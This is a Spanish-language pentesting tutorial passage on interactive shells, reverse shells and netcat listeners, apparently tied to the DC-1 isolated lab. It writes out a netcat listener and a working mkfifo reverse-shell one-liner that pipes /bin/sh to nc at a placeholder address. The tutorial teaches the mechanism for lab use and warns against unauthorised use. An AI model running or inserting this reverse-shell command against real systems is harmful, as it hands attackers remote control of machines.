## Shell interactiva, reverse shell y listener

Conseguir ejecución de código no es lo mismo que tener una shell cómoda. Esta
sección es **conceptual**: explica el mecanismo para entenderlo y reconocerlo,
ligado siempre a DC-1 dentro del laboratorio aislado; no es una receta para
usar contra cualquier objetivo.

### Tres formas de ejecutar comandos

- **Ejecución puntual sin shell**: muchos vectores de
  [RCE](#/biblioteca/conceptos/rce) solo permiten lanzar un comando y leer su
  salida, una vez cada vez (como una
  [webshell](#/biblioteca/conceptos/webshell) muy básica). Es funcional pero
  incómodo: cada orden nueva repite todo el proceso.
- **Shell interactiva**: una sesión continua en la que escribes órdenes y ves
  la salida como en una terminal normal, sin repetir la explotación en cada
  paso. Metasploit, por ejemplo, puede entregar directamente una sesión de
  comandos o de [Meterpreter](#/biblioteca/conceptos/meterpreter).
- **[Reverse shell](#/biblioteca/conceptos/reverse-shell)**: en lugar de que
  tú te conectes al objetivo, es el **objetivo** el que abre una conexión
  hacia tu máquina y te entrega una shell por ahí. Es el patrón habitual
  cuando el objetivo está detrás de un cortafuegos que bloquea conexiones
  entrantes pero permite salientes.

### El listener: quien espera la conexión

Para que una *reverse shell* funcione, algo tiene que estar escuchando en tu
máquina **antes** de disparar la explotación. Ese proceso se llama
[listener](#/biblioteca/conceptos/listener). La herramienta clásica es
`netcat`:

```
nc -lvnp 4444
```

(`-l` escucha, `-v` muestra detalle, `-n` evita resolver nombres, `-p` fija el
puerto). El objetivo, al ejecutar el código inyectado, abre una conexión hacia
tu IP y ese puerto; si todo coincide, el listener recibe la shell.

### `mkfifo`: una shell interactiva más cómoda

Una *reverse shell* básica suele llegar «pelada»: sin autocompletado, sin
historial, a veces sin mostrar bien lo que escribes. Un truco habitual para
mejorarla usa un **FIFO** (*first in, first out*, un archivo especial que
actúa de tubería) con
[`mkfifo`](#/biblioteca/conceptos/fifo-mkfifo):

```
mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <tu-ip> <puerto> > /tmp/f
```

La idea: la tubería conecta la entrada y la salida de una shell interactiva
(`sh -i`) con la conexión de red, de modo que lo que escribes en el listener
llega a la shell y lo que la shell responde vuelve por la misma conexión. El
resultado se parece mucho más a una terminal real.

### Trazabilidad y evidencias

Cada paso de esta cadena debe quedar registrado: el comando exacto lanzado, la
hora, el puerto usado, la salida obtenida. No por formalismo: porque un reto
(o una auditoría real) se demuestra con lo que se puede reproducir, y porque
la
[consolidación del acceso](#/biblioteca/conceptos/consolidacion-acceso)
—asegurarte de que puedes volver a entrar sin repetir la explotación entera—
también se documenta, no se da por supuesta.

:::precision No es un generador de cargas
Los comandos de esta sección ilustran el mecanismo con valores de ejemplo
(`4444`, `/tmp/f`). No son una plantilla lista para copiar contra un objetivo
real: cada reto define su propia IP, su propio puerto y sus propias
condiciones, y usarlos fuera de DC-1 sin autorización es ilegal.
:::
